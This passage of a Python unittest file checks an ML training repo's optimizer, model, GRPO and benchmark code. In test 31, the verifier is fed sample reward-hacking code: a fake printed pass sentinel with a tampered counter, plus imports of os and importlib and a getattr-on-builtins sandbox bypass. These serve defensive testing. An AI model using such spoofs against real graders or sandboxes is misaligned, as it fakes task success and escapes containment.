        self.assertIn("hardware_telemetry.json", tpu_src)
        self.assertLess(
            tpu_src.index("configure_multidevice_nccl_env("),
            tpu_src.index("import jax\n"),
        )
        self.assertLess(
            tpu_src.index("acquire_multidevice_clique_or_fallback("),
            tpu_src.index("local_streamer, elastic_batcher = build_data_stream("),
        )

    def test_29_spmd_float32_master_p_donation_conflict_invariants(self):
        """Regression test for Tesla T4 FP32 SPMD `Attempt to donate the same buffer twice in Execute()`
        (e.g. flattened argument 227 aliasing params index 1 `audio_stem.norm.weight`):
        1) init_spheroid_opt_state copies float32 master_p so it never aliases params at init;
        2) build_spmd_train_step_spheroid strips redundant float32 master_p keys across
           donate_argnums=(0, 1) while keeping BF16 master_p keys intact;
        3) spmd_step rehydrates stripped float32 master_p keys on return for checkpoint compatibility;
        4) Donation conflict errors automatically disable donation for that variant and retry safely.
        """
        import importlib.util
        import sys
        import types
        from unittest import mock

        opt_path = os.path.join(REPO_ROOT, "src", "jax", "spheroid_optimizer.py")
        with open(opt_path, "r", encoding="utf-8") as f:
            opt_src = f.read()

        # 1. Source invariants
        self.assertIn("master_p[k] = jnp.copy(p.astype(jnp.float32))", opt_src)
        self.assertIn("def _strip_redundant_f32_master_p(", opt_src)
        self.assertIn("def _is_donation_conflict_error(", opt_src)
        self.assertIn("donation_disabled_variants", opt_src)
        self.assertIn("donate_argnums = (0, 1) if allow_donate else ()", opt_src)

        # 2. Functional test with lightweight mocked JAX/jnp/sharding modules (container is stdlib-only)
        class _FakeDtype:
            def __init__(self, name: str, itemsize: int):
                self.name = name
                self.itemsize = itemsize

            def __eq__(self, other):
                return isinstance(other, _FakeDtype) and self.name == other.name

            def __repr__(self):
                return f"dtype({self.name})"

        f32_dt = _FakeDtype("float32", 4)
        bf16_dt = _FakeDtype("bfloat16", 2)

        class _FakeArray:
            def __init__(self, shape, dtype, tag=""):
                self.shape = tuple(shape)
                self.dtype = dtype
                self.tag = tag

        class _FakePartitionSpec:
            def __init__(self, *args):
                self.args = args

        class _FakeNamedSharding:
            def __init__(self, mesh, spec):
                self.mesh = mesh
                self.spec = spec

        donate_calls = []
        simulate_conflict = {"enabled": False}

        def _fake_jit(fn, in_shardings=None, out_shardings=None, donate_argnums=()):
            def _wrapped(*args):
                donate_calls.append((tuple(donate_argnums), dict(args[1].get("master_p", {}))))
                if simulate_conflict["enabled"] and donate_argnums == (0, 1):
                    raise ValueError(
                        "INVALID_ARGUMENT: Attempt to donate the same buffer twice in Execute() "
                        "(flattened argument 227, replica 0, partition 0, first use: 1)."
                    )
                p_in = args[0]
                opt_in = args[1]
                new_p = {k: _FakeArray(v.shape, v.dtype, tag=f"updated:{k}") for k, v in p_in.items()}
                new_mp = {k: _FakeArray(v.shape, f32_dt, tag=f"mp:{k}") for k, v in opt_in.get("master_p", {}).items()}
                new_opt = dict(opt_in)
                new_opt["master_p"] = new_mp
                return new_p, new_opt, _FakeArray((), f32_dt, tag="loss")

            return _wrapped

        def _tree_map(fn, tree, *rest):
            if isinstance(tree, dict):
                return {k: _tree_map(fn, tree[k], *(r[k] for r in rest)) for k in tree}
            return fn(tree, *rest)

        fake_jnp = types.SimpleNamespace(
            float32=f32_dt,
            bfloat16=bf16_dt,
            ndarray=_FakeArray,
            int32="int32",
            asarray=lambda x, dtype=None: _FakeArray(getattr(x, "shape", ()), dtype or f32_dt),
            copy=lambda x: _FakeArray(x.shape, x.dtype, tag="copy"),
        )
        fake_jax = types.SimpleNamespace(
            Array=_FakeArray,
            jit=_fake_jit,
            device_put=lambda x, sh=None: x,
            numpy=fake_jnp,
            lax=types.SimpleNamespace(),
            tree_util=types.SimpleNamespace(tree_map=_tree_map),
            sharding=types.SimpleNamespace(
                Mesh=object, NamedSharding=_FakeNamedSharding, PartitionSpec=_FakePartitionSpec
            ),
        )
        fake_v5_model = types.SimpleNamespace(
            ModelConfigV5=object,
            training_rollout=lambda **kw: None,
            apply_repetition_penalty_to_logits=lambda x, **kw: x,
        )
        fake_scmer = types.SimpleNamespace(compute_scmer_step=lambda *a, **kw: _FakeArray((), f32_dt))
        fake_neg_cov = types.SimpleNamespace(compute_negative_covariance_step=lambda *a, **kw: _FakeArray((), f32_dt))

        # Ensure src.jax.sharding loads cleanly against fake_jax/fake_jnp
        fake_src_pkg = types.ModuleType("src")
        fake_src_jax_pkg = types.ModuleType("src.jax")

        with mock.patch.dict(
            sys.modules,
            {
                "jax": fake_jax,
                "jax.numpy": fake_jnp,
                "jax.lax": fake_jax.lax,
                "jax.tree_util": fake_jax.tree_util,
                "jax.sharding": fake_jax.sharding,
                "src": fake_src_pkg,
                "src.jax": fake_src_jax_pkg,
                "src.jax.v5_model": fake_v5_model,
                "src.jax.scmer": fake_scmer,
                "src.jax.negative_covariance": fake_neg_cov,
            },
        ):
            sh_spec = importlib.util.spec_from_file_location(
                "src.jax.sharding", os.path.join(REPO_ROOT, "src", "jax", "sharding.py")
            )
            sh_mod = importlib.util.module_from_spec(sh_spec)
            sys.modules["src.jax.sharding"] = sh_mod
            sh_spec.loader.exec_module(sh_mod)

            opt_spec = importlib.util.spec_from_file_location("src.jax.spheroid_optimizer", opt_path)
            opt_mod = importlib.util.module_from_spec(opt_spec)
            sys.modules["src.jax.spheroid_optimizer"] = opt_mod
            opt_spec.loader.exec_module(opt_mod)

            mesh = types.SimpleNamespace(shape={"fsdp": 2, "mp": 1})

            # Case A: Mixed BF16 + FP32 params (e.g. TPU mixed precision where 1D norm is float32)
            sample_p_mixed = {
                "audio_stem.norm.weight": _FakeArray((512,), f32_dt, "p_norm"),
                "core.proj.weight": _FakeArray((384, 384), bf16_dt, "p_proj"),
            }
            sample_opt_mixed = {
                "step": _FakeArray((), f32_dt),
                "m": {k: _FakeArray(v.shape, bf16_dt) for k, v in sample_p_mixed.items()},
                "v": {k: _FakeArray(v.shape, f32_dt) for k, v in sample_p_mixed.items()},
                "master_p": {
                    "audio_stem.norm.weight": _FakeArray((512,), f32_dt, "mp_norm"),
                    "core.proj.weight": _FakeArray((384, 384), f32_dt, "mp_proj"),
                },
                "power_v": {},
                "diag": {},
            }

            spmd_step = opt_mod.build_spmd_train_step_spheroid(
                config=object(),
                buffers=(_FakeArray((4,), "int32"), _FakeArray((4,), "int32")),
                mesh=mesh,
                sample_params=sample_p_mixed,
                sample_opt_state=sample_opt_mixed,
                grad_accum=1,
                donate=True,
            )

            donate_calls.clear()
            new_p, new_opt, _ = spmd_step(
                sample_p_mixed,
                sample_opt_mixed,
                _FakeArray((4, 1), "int32"),
                _FakeArray((4, 16), "int32"),
                1e-4,
            )
            self.assertEqual(len(donate_calls), 1)
            donated_argnums, mp_sent_to_jit = donate_calls[0]
            self.assertEqual(donated_argnums, (0, 1))
            self.assertNotIn("audio_stem.norm.weight", mp_sent_to_jit)
            self.assertIn("core.proj.weight", mp_sent_to_jit)
            # Rehydrated on return so checkpointing sees all keys
            self.assertEqual(set(new_opt["master_p"].keys()), set(sample_p_mixed.keys()))
            self.assertIs(new_opt["master_p"]["audio_stem.norm.weight"], new_p["audio_stem.norm.weight"])

            # Case B: Pure FP32 (Tesla T4) -> ALL float32 master_p stripped across JIT, rehydrated on return,
            # and simulated donation error triggers safe automatic fallback to donate_argnums=().
            sample_p_f32 = {
                "audio_stem.norm.weight": _FakeArray((512,), f32_dt, "p_norm"),
                "core.proj.weight": _FakeArray((384, 384), f32_dt, "p_proj"),
            }
            sample_opt_f32 = {
                "step": _FakeArray((), f32_dt),
                "m": {k: _FakeArray(v.shape, f32_dt) for k, v in sample_p_f32.items()},
                "v": {k: _FakeArray(v.shape, f32_dt) for k, v in sample_p_f32.items()},
                "master_p": {
                    "audio_stem.norm.weight": _FakeArray((512,), f32_dt, "mp_norm"),
                    "core.proj.weight": _FakeArray((384, 384), f32_dt, "mp_proj"),
                },
                "power_v": {},
                "diag": {},
            }

            spmd_step_f32 = opt_mod.build_spmd_train_step_spheroid(
                config=object(),
                buffers=(_FakeArray((4,), "int32"), _FakeArray((4,), "int32")),
                mesh=mesh,
                sample_params=sample_p_f32,
                sample_opt_state=sample_opt_f32,
                grad_accum=1,
                donate=True,
            )

            donate_calls.clear()
            simulate_conflict["enabled"] = True
            new_p2, new_opt2, _ = spmd_step_f32(
                sample_p_f32,
                sample_opt_f32,
                _FakeArray((4, 1), "int32"),
                _FakeArray((4, 16), "int32"),
                1e-4,
            )
            # First attempt with (0, 1) raised conflict, second succeeded with ()
            self.assertEqual([c[0] for c in donate_calls], [(0, 1), ()])
            self.assertEqual(donate_calls[0][1], {})
            self.assertEqual(set(new_opt2["master_p"].keys()), set(sample_p_f32.keys()))

            # Subsequent call stays on safe non-donating variant directly
            donate_calls.clear()
            spmd_step_f32(
                new_p2,
                new_opt2,
                _FakeArray((4, 1), "int32"),
                _FakeArray((4, 16), "int32"),
                1e-4,
            )
            self.assertEqual([c[0] for c in donate_calls], [()])

    def test_30_shell_collapse_and_outer_relay_bypass_fixes(self):
        """Regression test for v5_micro weight collapse and outer-shell relay bypass fixes:
        1) SwiGLU MLPs (core.intra_swiglu.*, core.sync_inward_phi.*) are excluded from
           RECURRENT_KEYS spectral clamping in both JAX & PyTorch optimizers, while linear
           recurrent operators retain contractive spectral bounds;
        2) shell_gains floor is raised to 0.15 and sync_inward_beta is clamped in [-2.0, 1.2]
           in both JAX and PyTorch SpheroidOptimizer (matching non-collapsing inits);
        3) Under use_sync_inward_cascade=True, both JAX and PyTorch use the balanced [0.5 .. 1.0]
           radial profile and read motor surface from post-cascade inner shells [1..max(2, K//2));
        4) JAX Pure-TF skips vectorized precompute when efference mutates post-cascade surface.
        """
        jax_opt_path = os.path.join(REPO_ROOT, "src", "jax", "spheroid_optimizer.py")
        pt_opt_path = os.path.join(REPO_ROOT, "src", "pytorch", "spheroid_optimizer.py")
        jax_model_path = os.path.join(REPO_ROOT, "src", "jax", "v5_model.py")
        pt_model_path = os.path.join(REPO_ROOT, "src", "pytorch", "spheroid_v5.py")

        with open(jax_opt_path, "r", encoding="utf-8") as f:
            jax_opt_src = f.read()
        with open(pt_opt_path, "r", encoding="utf-8") as f:
            pt_opt_src = f.read()
        with open(jax_model_path, "r", encoding="utf-8") as f:
            jax_model_src = f.read()
        with open(pt_model_path, "r", encoding="utf-8") as f:
            pt_model_src = f.read()

        # 1. Inspect RECURRENT_KEYS in JAX optimizer AST without requiring full JAX runtime
        jax_opt_tree = ast.parse(jax_opt_src)
        recurrent_keys = None
        for node in ast.walk(jax_opt_tree):
            if isinstance(node, ast.AnnAssign) and isinstance(node.target, ast.Name) and node.target.id == "RECURRENT_KEYS":
                recurrent_keys = ast.literal_eval(node.value)
                break
        self.assertIsNotNone(recurrent_keys)
        for swiglu_k in (
            "core.intra_swiglu.w_gate",
            "core.intra_swiglu.w_val",
            "core.intra_swiglu.w_down",
            "core.sync_inward_phi.w_gate",
            "core.sync_inward_phi.w_val",
            "core.sync_inward_phi.w_down",
        ):
            self.assertNotIn(swiglu_k, recurrent_keys)
        for lin_k in ("core.w_radial_in", "core.w_radial_out", "core.shortcut_weight"):
            self.assertIn(lin_k, recurrent_keys)

        # 2. Verify JAX & PyTorch structural clamp bounds & functional _get_scalar_bounds parity
        self.assertIn('elif "shell_gains" in k:\n                    p_updated = jnp.clip(p_updated, 0.15, 2.0)', jax_opt_src)
        self.assertNotIn("jnp.clip(p_updated, 0.02, 2.0)", jax_opt_src)
        self.assertIn('elif "sync_inward_beta" in k:\n                    p_updated = jnp.clip(p_updated, -2.0, 1.2)', jax_opt_src)

        pt_opt_tree = ast.parse(pt_opt_src)
        bounds_fn_node = None
        for node in ast.walk(pt_opt_tree):
            if isinstance(node, ast.FunctionDef) and node.name == "_get_scalar_bounds":
                bounds_fn_node = node
                break
        self.assertIsNotNone(bounds_fn_node)
        bounds_ns = {"Optional": None, "Tuple": None}
        bounds_mod = ast.Module(body=[ast.fix_missing_locations(bounds_fn_node)], type_ignores=[])
        bounds_fn_node.returns = None
        for arg in bounds_fn_node.args.args:
            arg.annotation = None
        exec(compile(bounds_mod, pt_opt_path, "exec"), bounds_ns)
        get_bounds = bounds_ns["_get_scalar_bounds"]
        self.assertEqual(get_bounds("volumetric_core.shell_gains"), (0.15, 2.0))
        self.assertEqual(get_bounds("volumetric_core.sync_inward_beta"), (-2.0, 1.2))
        self.assertEqual(get_bounds("volumetric_core.radial_mix_scale"), (0.02, 1.0))
        self.assertEqual(get_bounds("volumetric_core.shortcut_mix_scale"), (0.01, 1.0))
        self.assertEqual(get_bounds("motor_decoder.shell_scale"), (0.05, 5.0))
        self.assertIsNone(get_bounds("motor_decoder.head.weight"))
        self.assertIn('"param_bounds": scalar_bounds', pt_opt_src)
        self.assertIn("work_p.clamp_(b_min, b_max)", pt_opt_src)

        # 3. Verify init values match clamp floors/ceilings in both JAX and PyTorch
        self.assertIn('"core.shell_gains": jnp.ones(K, dtype=jnp.float32) * 0.15', jax_model_src)
        self.assertIn('params["core.sync_inward_beta"] = jnp.full((K - 1,), 1.0, dtype=jnp.float32)', jax_model_src)
        self.assertIn("self.shell_gains = nn.Parameter(torch.ones(num_shells) * 0.15)", pt_model_src)
        self.assertIn("self.sync_inward_beta = nn.Parameter(torch.full((num_shells - 1,), 1.0, dtype=torch.float32))", pt_model_src)

        # 4. Verify balanced radial profile & post-cascade inner-shell surface readout in both models
        self.assertIn("def _compute_radial_profile_jax(", jax_model_src)
        self.assertIn("def _extract_surface_readout_jax(", jax_model_src)
        self.assertIn("0.5 + 0.5 * (jnp.arange(num_shells, dtype=jnp.float32) / float(num_shells - 1))", jax_model_src)
        self.assertIn("inner_end = max(2, K // 2)", jax_model_src)
        self.assertIn("state[:, 1:inner_end, :]", jax_model_src)
        # Ensure all JAX forward / prefill / tri-stream entry points invoke helpers
        self.assertEqual(jax_model_src.count("_compute_radial_profile_jax("), 6)  # 1 def + 5 call sites
        self.assertEqual(jax_model_src.count("_extract_surface_readout_jax("), 4)  # 1 def + 3 call sites
        self.assertIn("not (use_per_tok_eff_cfg and (use_cent_readout_cfg or use_sync_inward_cfg))", jax_model_src)

        self.assertIn("def _extract_surface_readout(self, state: torch.Tensor)", pt_model_src)
        self.assertIn("def _compute_radial_profile(self, device: torch.device, dtype: torch.dtype = torch.float32)", pt_model_src)
        self.assertIn("use_sync_inward_cascade=getattr(self.config, \"use_sync_inward_cascade\", False)", pt_model_src)
        self.assertIn("sf = self.motor_decoder._extract_surface_readout(st_out)", pt_model_src)
        self.assertNotIn("sf = st_out[:, -1, :]", pt_model_src)
        self.assertEqual(pt_model_src.count("self._compute_radial_profile("), 4)  # 4 call sites

        # Verify numerical math invariant for radial profile & surface slice ranges across K=1,2,4,8,32
        for k in (1, 2, 4, 8, 32):
            if k > 1:
                sync_prof = [0.5 + 0.5 * (i / float(k - 1)) for i in range(k)]
                self.assertAlmostEqual(sync_prof[0], 0.5, places=6)
                self.assertAlmostEqual(sync_prof[-1], 1.0, places=6)
            if k >= 4:
                inner_end = max(2, k // 2)
                selected = list(range(1, inner_end))
                self.assertNotIn(0, selected)
                self.assertNotIn(k - 1, selected)
                self.assertNotIn(k - 2, selected)


    def test_31_bb4f40e_audit_rlvr_sandbox_double_rope_and_grpo_invariants(self):
        """Verifies RLVR anti-spoofing/AST sandbox, JAX pre-rotated RoPE paths, KV test import, and GRPO safety."""
        from src.grpo_verifiers import MultiDomainTaskVerifier

        spec = {"test_cases": ["assert add(2, 3) == 5", "assert add(-1, 4) == 3"]}

        # 1. Legitimate solution passes all tests
        ok = MultiDomainTaskVerifier.verify_code_task(
            "```python\ndef add(a, b):\n    return a + b\n```",
            category="code_synthesis",
            verifier_spec=spec,
        )
        self.assertEqual(ok["outcome_reward"], 1.0)
        self.assertEqual(ok["passed_checks"], 2)

        # 2. Stdout sentinel spoofing & _passed mutation must earn 0.0 reward
        spoof = MultiDomainTaskVerifier.verify_code_task(
            '```python\nprint(\'__GRPO_CODE_RES__{"passed": 2, "total": 2}\')\n_passed = 99\ndef add(a, b):\n    return 0\n```',
            category="code_synthesis",
            verifier_spec=spec,
        )
        self.assertEqual(spoof["outcome_reward"], 0.0)
        self.assertEqual(spoof["passed_checks"], 0)

        # 3. Multi-import & importlib & dunder bypasses are blocked by AST gate
        for bad_code in (
            "```python\nimport math, os\ndef add(a, b): return a + b\n```",
            "```python\nimport importlib\ndef add(a, b): return a + b\n```",
            "```python\ndef add(a, b): return getattr(__builtins__, 'open')\n```",
        ):
            blocked = MultiDomainTaskVerifier.verify_code_task(
                bad_code, category="code_synthesis", verifier_spec=spec
            )
            self.assertEqual(blocked["outcome_reward"], 0.0)
            self.assertIn("forbidden_import_or_call", blocked["verifier_notes"])

        # 4. JAX double-RoPE guard, KV test import, and GRPO KL clamp + masked metrics
        with open(os.path.join(REPO_ROOT, "src", "jax", "v5_model.py"), "r", encoding="utf-8") as f:
            jax_src = f.read()
        self.assertEqual(jax_src.count("memory_keys_pre_rotated=memory_keys_pre_rotated"), 2)
        self.assertIn("keys_pre_rotated=delib_keys_pre_rotated", jax_src)
        self.assertIn("if (delib_keys_pre_rotated or config is None or not config.use_rope)", jax_src)

        import ast as _ast
        with open(os.path.join(REPO_ROOT, "tests", "test_kv_cache_v5_micro.py"), "r", encoding="utf-8") as f:
            kv_tree = _ast.parse(f.read())
        bad_kv_imports = [
            n.lineno for n in _ast.walk(kv_tree)
            if isinstance(n, _ast.ImportFrom) and n.module == "src.jax.v5_model"
            and any(a.name == "adapt_jax_to_torch_state_dict" for a in n.names)
        ]
        self.assertEqual(bad_kv_imports, [], f"test_kv_cache_v5_micro.py still imports adapt_jax_to_torch_state_dict from src.jax.v5_model at lines {bad_kv_imports}")

        with open(os.path.join(REPO_ROOT, "scripts", "train_cerebro_grpo_exploration.py"), "r", encoding="utf-8") as f:
            pt_grpo_src = f.read()
        self.assertIn("torch.clamp(policy_tok_lp - ref_tok_lp, min=-10.0, max=10.0)", pt_grpo_src)
        self.assertIn("masked_mean_ratio = (ratio * mask).sum() / valid_tok_denom", pt_grpo_src)

        with open(os.path.join(REPO_ROOT, "src", "jax", "grpo_knowledge.py"), "r", encoding="utf-8") as f:
            jax_grpo_src = f.read()
        self.assertIn("jnp.sum(ratio * mask) / valid_tok_denom", jax_grpo_src)

    def test_32_evaluation_benchmark_audit_invariants(self):
        """Verifies evaluation benchmark harness invariants across eval_runtime and benchmark suites."""
        with open(os.path.join(REPO_ROOT, "src", "jax", "eval_runtime.py"), "r", encoding="utf-8") as f:
            eval_rt_src = f.read()
        # 1. Clean evaluation config & disabled anchor loss in _get_scorer and compute_loss
        self.assertIn("def _build_eval_config(self) -> ModelConfigV5:", eval_rt_src)
        self.assertEqual(eval_rt_src.count("use_anchor_loss=False"), 2)
        self.assertIn('"use_energy_regularization": False', eval_rt_src)
        self.assertIn('"use_adaptive_thinking": False', eval_rt_src)
        self.assertIn("elif bos_id is not None and prompt_ids[0] != int(bos_id):", eval_rt_src)
        self.assertIn("full_prompt_deliberation: Optional[bool] = None", eval_rt_src)

        # 2. Industry benchmark harness invariants
        with open(os.path.join(REPO_ROOT, "scripts", "benchmark_industry_standard.py"), "r", encoding="utf-8") as f:
            bench_src = f.read()
        self.assertIn("def _clean_hellaswag_text(text: str) -> str:", bench_src)
        self.assertIn("def _build_arc_prompt(fs_prefix: str, question: str, protocol: str)", bench_src)
        self.assertIn("max_new_tokens=128", bench_src)
        self.assertIn("temperature=0.0", bench_src)

        # Load pure-Python helper functions from benchmark_industry_standard without requiring jax/datasets
        import ast as _ast
        tree = _ast.parse(bench_src)
        helper_names = {
            "_clean_hellaswag_text",
            "_encode_prompt_with_bos",
            "_encode_prompt_and_continuation",
            "_normalize_numeric_str",
            "extract_numerical_answer",
            "_format_arc_fewshot_prefix",
            "_build_arc_prompt",
        }
        helper_mod = _ast.Module(
            body=[
                n for n in tree.body
                if isinstance(n, _ast.FunctionDef) and n.name in helper_names
            ],
            type_ignores=[],
        )
        from typing import Any, Dict, List, Optional, Tuple
        ns = {
            "re": re,
            "Optional": Optional,
            "List": List,
            "Dict": Dict,
            "Any": Any,
            "Tuple": Tuple,
            "format_stimulus_prompt": lambda p: f"<stim> {p.strip()} </stim>",
        }
        exec(compile(helper_mod, "<benchmark_helpers>", "exec"), ns)

        # Verify _encode_prompt_and_continuation prevents SentencePiece Prepend('▁') double-space (29871) token
        class _DummySentencePieceTokenizer:
            bos_token_id = 1
            def encode(self, text: str, add_special_tokens: bool = False) -> List[int]:
                del add_special_tokens
                # Mirrors data/tokenizer/tokenizer.json: Prepend('▁') + Replace(' ', '▁')
                norm = "▁" + text.replace(" ", "▁")
                out: List[int] = []
                i = 0
                while i < len(norm):
                    if norm.startswith("▁Answer:", i):
                        out.extend([673, 29901])
                        i += len("▁Answer:")
                    elif norm.startswith("▁water", i):
                        out.append(4094)
                        i += len("▁water")
                    elif norm.startswith("▁A", i):
                        out.append(319)
                        i += len("▁A")
                    elif norm[i] == "▁":
                        out.append(29871)
                        i += 1
                    else:
                        out.append(ord(norm[i]))
                        i += 1
                return out

        sp_tok = _DummySentencePieceTokenizer()
        # Naive encoding of " water" emits bogus leading 29871 ('▁') token
        self.assertEqual(sp_tok.encode(" water", add_special_tokens=False), [29871, 4094])
        # Contiguous pair encoding eliminates 29871 and yields [4094] ('▁water')
        p_ids_sp, c_ids_sp = ns["_encode_prompt_and_continuation"](sp_tok, "Answer:", "water", 128)
        self.assertEqual(p_ids_sp, [1, 673, 29901])
        self.assertEqual(c_ids_sp, [4094])
        self.assertNotIn(29871, c_ids_sp)

        # Verify HellaSwag ActivityNet marker cleanup
        cleaned_hs = ns["_clean_hellaswag_text"](
            "[header] How to bake a cake [title] Preheat the oven [step] Set temperature to 350."
        )
        self.assertNotIn("[header]", cleaned_hs)
        self.assertNotIn("[title]", cleaned_hs)
        self.assertNotIn("[step]", cleaned_hs)
        self.assertIn("How to bake a cake. Preheat the oven", cleaned_hs)

        # Verify GSM8K numerical extraction handles commas, decimals, dollar signs, and trailing .0
        extract_fn = ns["extract_numerical_answer"]
        self.assertEqual(extract_fn("Step 1: 500 * 3 = 1,500. #### $1,500.00"), "1500")
        self.assertEqual(extract_fn("Therefore, the answer is $12,345.5"), "12345.5")
        self.assertEqual(extract_fn("We get 20 + 1.5 = 21.5 liters in total."), "21.5")
        self.assertEqual(extract_fn("Total cost is 1,000 dollars."), "1000")

        # Verify ARC few-shot prompt building does not double-wrap <stim>...</stim> in stim_act mode
        sample_fs = [{"question": "What is H2O?", "choices": ["Water", "Salt"], "answer_idx": 0}]
        fs_stim = ns["_format_arc_fewshot_prefix"](sample_fs, protocol="stim_act")
        prompt_stim, eff_proto = ns["_build_arc_prompt"](fs_stim, "What is NaCl?", "stim_act")
        self.assertEqual(eff_proto, "raw")
        self.assertEqual(prompt_stim.count("<stim>"), 2)
        self.assertEqual(prompt_stim.count("</stim>"), 2)
        self.assertTrue(prompt_stim.endswith("<act>"))

        # 3. Verify frontier suite boundary slicing, extensive benchmark key lookup, and JAX v5_model mask guard
        with open(os.path.join(REPO_ROOT, "scripts", "benchmark_frontier_suite.py"), "r", encoding="utf-8") as f:
            frontier_src = f.read()
        self.assertIn('full_raw = tokenizer.encode(f"{ctx} {cont}", add_special_tokens=False)', frontier_src)

        with open(os.path.join(REPO_ROOT, "scripts", "run_extensive_full_benchmark.py"), "r", encoding="utf-8") as f:
            ext_src = f.read()
        self.assertIn('p_data.get("regex_accuracy_percent"', ext_src)
        self.assertIn('tot.get("regex_accuracy_percent"', ext_src)

        with open(os.path.join(REPO_ROOT, "src", "jax", "v5_model.py"), "r", encoding="utf-8") as f:
            v5_jax_src = f.read()
        self.assertIn("attn_mask=target_valid[:, :, :, 1:].at[:, :, :, 0].set(True)", v5_jax_src)
        self.assertIn("tf_k = (tf_k * valid_kv).astype(target_dtype)", v5_jax_src)
        self.assertIn("inner_w = jax.nn.softmax(shell_score[1:inner_end].astype(jnp.float32), axis=0)", v5_jax_src)
        self.assertIn("def _parallel_delib_probe(p_in_all):", v5_jax_src)

        with open(os.path.join(REPO_ROOT, "src", "pytorch", "spheroid_v5.py"), "r", encoding="utf-8") as f:
            v5_pt_src = f.read()
        self.assertIn("inner_w = F.softmax(self.shell_score[1:inner_end].float(), dim=0).view(1, -1, 1)", v5_pt_src)
        self.assertIn("def _apply_causal_deliberation_probe_step(", v5_pt_src)
        self.assertIn("def _compute_causal_deliberation_probe_seq(", v5_pt_src)


if __name__ == "__main__":
    unittest.main(verbosity=2)
